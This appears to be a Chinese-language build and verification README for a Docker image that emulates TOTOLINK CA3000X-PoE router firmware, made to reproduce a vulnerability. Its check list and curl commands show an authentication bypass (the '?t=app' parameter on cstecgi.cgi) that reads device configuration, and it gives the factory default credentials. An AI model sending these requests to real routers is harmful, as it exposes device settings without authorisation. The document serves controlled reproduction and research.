# 固件拟真镜像说明

本文件面向拿到镜像/tar 的人；与 `MANIFEST.json` 的 `images[role=firmware]` 中
`firmware` / `emulation` / `checks` / `verification` 字段一致。

## 固件来源与校验

- 厂商 / 产品 / 版本：TOTOLINK / CA3000X-PoE（硬件型号 AP0190A；MediaTek MT7981，
  OpenWrt 21.02-SNAPSHOT `aarch64_cortex-a53`）/ V9.4.0cu.905
- 原厂固件文件名：`CA3000X_V9.4.0cu.905_EN.web`
- 固件 sha256：`6f671f791923ce3e2f8f9636492e9076164dcffbf0e2f4c11d0287b31cd4eac9`（15,678,279 字节）
- 获取来源与授权：TOTOLINK 越南官网下载中心（`https://www.totolink.vn/support/download-center.html`
  → CA3000X-PoE → Firmware → EN_V9.4.0cu.905），直链
  `https://www.totolink.vn/public/uploads/product/CA3000X-PoE/files/CA3000X_V9.4.0cu.905_EN.web`；
  公开可下载的厂商固件，仅用于受控环境下的漏洞复现与研究。
- 版本回退：无（`requested_version = 9.4.0cu.905`，`fallback = false`，下载的就是公告同版本）。

## 提取与 rootfs

- 解包工具与方式：固件 `.web` 本身是 tar 归档（`sysupgrade-totolink-ap0190-nand/` 下 `CONTROL`、
  `kernel`、`root` 三项），用 GNU tar 解出；`kernel` 是设备树 blob（FDT，未启动）；`root` 是
  squashfs 4.0（xz 压缩，12,613,632 字节），用自写 `work/extract_rootfs.py` +
  PySquashfsImage 0.9.0 解出 2,035 个普通文件、393 个符号链接、117 个目录（无越界链接；
  设备节点 `/dev/console` 未创建，容器内 /dev 由 Docker 挂载）。
- 原始 rootfs sha256：`e1642d67375c9b6e21bd5088898add4c1d94af08b308b48ee2602b484f51b0d1`
  （即固件 tar 内 `root` 分区的 sha256）
- 对 rootfs 的改动集（与 `firmware.modifications` 一致）：

  - 加入 `/emu/busybox` 与 `/emu/{sh,mkdir,rm,touch,ls,date,sleep}` 符号链接（x86_64 busybox:musl
    1.38.0 静态，sha256 `3d366d1a2e500f188f0fe72e5fa2020db800c3f1654c697e55026c565f642a42`），
    仅供 `/entrypoint.sh` 使用。rootfs 内 2,035 个普通文件与 393 个符号链接保持原厂内容，**未删除、
    未裁剪任何文件**（未对固件镜像做瘦身）。
  - 加入 `/emu/qemu-aarch64-static`（qemu-user 7.2.22，Debian `qemu-user-static`
    7.2+dfsg-7+deb12u18+b3，x86_64 静态，sha256
    `4f55e2e88dc05dc0f619562d5795b8eb25ed2ad2547504fb4835207a6911c350`），用于直接运行原厂
    AArch64 musl 二进制 `/usr/sbin/shttpd`。不注册宿主 binfmt，不申请 `--privileged` / `--cap-add` /
    `--device` / `--network host`。
  - 新增 `/entrypoint.sh`（PID1 手写启动）：`mkdir -p /var/log /var/run /var/lock /var/cste`，
    删除并重建空会话存储 `/var/cste/temp_status`（等价 `/usr/bin/cs_init` 的
    `mkdir -p /tmp/cste; touch /var/cste/temp_status`；本 rootfs 中 `/var -> tmp`），随后
    `exec /emu/qemu-aarch64-static /usr/sbin/shttpd -root /web -ports 80`（与厂商
    `/etc/init.d/shttpd` 的命令行一致）。不执行 OpenWrt `rcS`/procd，不执行 `/usr/bin/cs_init`，
    不加载内核模块。
  - 镜像 `FROM scratch`，仅加入 `/emu/*` 与 `/entrypoint.sh`；容器运行时 `/dev`、`/proc`、`/sys` 与
    `/etc/{hosts,hostname,resolv.conf}` 由 Docker 挂载并覆盖 rootfs 同名路径。

## 仿真方式与保真等级

- fidelity：`rootfs-userspace`
- emulation.mode / arch：`qemu-user` / `aarch64`
- 启动方式（entrypoint / PID1）：`CMD ["/entrypoint.sh"]`，脚本先建会话存储，再 `exec` qemu-user
  运行原厂 `/usr/sbin/shttpd -root /web -ports 80`（进程即 PID1，容器退出即服务停止）。容器内服务
  监听 80/tcp（`docker run -P` 随机映射到宿主；本流程测试时宿主端口 32823，非固定）。
- 镜像 tag / digest：`ca3000x_full:9.4.0cu.905`（完整名带插件配置的镜像前缀）/
  `sha256:70929641c28c46c916f4ad26ac5838deecb8a5442970e6c463ae0d11d458c4f9`；
  交付 tar 的 `tar_sha256` / `tar_bytes` 见 `MANIFEST.json`。

## 已知偏差与无法仿真部分

（逐条对应 MANIFEST `emulation.limitations`）

- qemu-user 用户态仿真，**不是**整机仿真：无 guest 内核、无设备树（固件 tar 中的 `kernel` 分区未启动）、
  无内核模块（MT7981 平台 / switch / 无线 / PoE 驱动无法加载）。
- 无 MTD/闪存分区（`/dev/mtd*`、factory/ART 分区）：没有出厂 MAC、序列号、wifi 校准数据；读 `/proc/mtd`
  的厂商工具（`cs mac` 等）不可用；Web 界面显示的 MAC/配置来自 `etc/config` 的出厂配置值。
- 只启动厂商 Web 服务 `/usr/sbin/shttpd`；OpenWrt `rcS`/procd 与 `/etc/init.d/*` 的其它守护进程
  （dropbear、dnsmasq、odhcpd、easymesh、wifi、cloudac 等）以及 `/usr/bin/cs_init` 未执行；
  `/var/cste/temp_status` 由 entrypoint 预创建（设备上由 `cs_init` 创建）。
- 无无线射频、无 PoE/交换机端口、无硬件 ioctl / 看门狗 / LED：涉及接口、射频、流量统计、云端回调的
  handler 可能失败或返回出厂默认值；本次复现只用到配置读取类 handler（`getSysStatusCfg`、`getLanCfg`、
  `getWizardCfg`）。
- Docker 运行时挂载 `/dev`（含 `/dev/urandom`，shttpd 启动时据此生成 `session_id`）、`/proc`、`/sys`
  与 `/etc/{hosts,hostname,resolv.conf}`，覆盖 rootfs 同名路径；容器内进程以 root 运行。
- 出厂配置：`etc/config/system` 的 `main` 段是 `admin` / `admin`（`password_md5=21232f...`）；但本镜像里
  `loginAuth` 登录流程未跑通（提交 md5("admin") 被拒，`pass_error_flag` 递增，多次失败后返回
  `Login restricted`）。漏洞验证不依赖登录。
- 无持久化卷：容器重启/重建后 `/tmp`（=`/var`）清空，`/var/cste/temp_status` 每次启动重建，状态回到出厂态。

## 设备身份与默认凭据

- NVRAM/MAC/序列号/hostname 生成规则：**未合成设备身份**。本镜像没有 NVRAM/MTD，也没有改任何配置；
  hostname（`TOTOLINK`）、MAC（`1C:F4:08:53:15:6C` 等）、型号/版本均直接来自固件自带的 `etc/config/*`
  原厂值（`getSysStatusCfg` 的 `sn` 字段为空，因为设备上该值来自 factory 分区）。
- 默认凭据：`admin` / `admin`（固件 `etc/config/system` 默认值；**仅限受控实验环境**；实测 `loginAuth`
  在本镜像里不接受该口令，见上节）。
- 重置与持久化：无卷、无持久化；删除容器即重置，`docker restart` 会重跑 entrypoint 并重建会话存储。

## 验证方式与结果

- 固件验收命令：`bash "$KIT/scripts/firmware-verify.sh" <镜像名> --project . --wait 60 --update-manifest`
  （`$KIT` = 插件 kit 目录）
- checks 数量与内容（6 条）：
  1. `web-index`：GET `/index.html` → 200，响应含 `/login.html`
  2. `web-root-redirect`：GET `/` → 302
  3. `cgi-auth-required`：POST `/cgi-bin/cstecgi.cgi`，body `{"topicurl":"getWizardCfg"}` → 200，含 `token invalid`
  4. `cgi-t-app-bypass-sysstatus`：POST `/cgi-bin/cstecgi.cgi?t=app`，body `{"topicurl":"getSysStatusCfg"}` → 200，含 `CA3000X-PoE`
  5. `cgi-t-app-bypass-wizard`：POST `/cgi-bin/cstecgi.cgi?t=app`，body `{"topicurl":"getWizardCfg"}` → 200，含 `russiaSupport`
  6. `tcp-80`：80/tcp 连通
- 重启验证：`firmware.restart = true`，`docker restart` 后 6 条 checks 全部复测通过（`restart_ok = true`）。
- 最近一次结果：`FIRMWARE_VERIFY: PASS checks=6 manifest=updated`（回写 `verification` 于镜像 digest
  `sha256:70929641c28c46c916f4ad26ac5838deecb8a5442970e6c463ae0d11d458c4f9`）。
- 快速验证 URL/命令：

  ```bash
  docker run -dP --name ca3000x-cve "$IMG"
  PORT=$(docker port ca3000x-cve 80/tcp | head -1 | sed 's/.*://')
  curl --noproxy '*' -sS -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:$PORT/index.html"
  curl --noproxy '*' -sS -X POST "http://127.0.0.1:$PORT/cgi-bin/cstecgi.cgi?t=app" \
       -H 'Content-Type: application/json' --data '{"topicurl":"getSysStatusCfg"}'
  ```

## 安全声明

- 该镜像运行的是厂商固件二进制（不可信代码），但只通过随机发布的 HTTP 端口提供服务；不要在公网或不可信
  网络上暴露，默认口令弱（`admin`/`admin`），且存在未认证即可读取配置的已知漏洞（CVE-2026-156281）。
- 镜像内没有挂载宿主目录/凭据，没有 docker.sock，不需要任何特权能力。
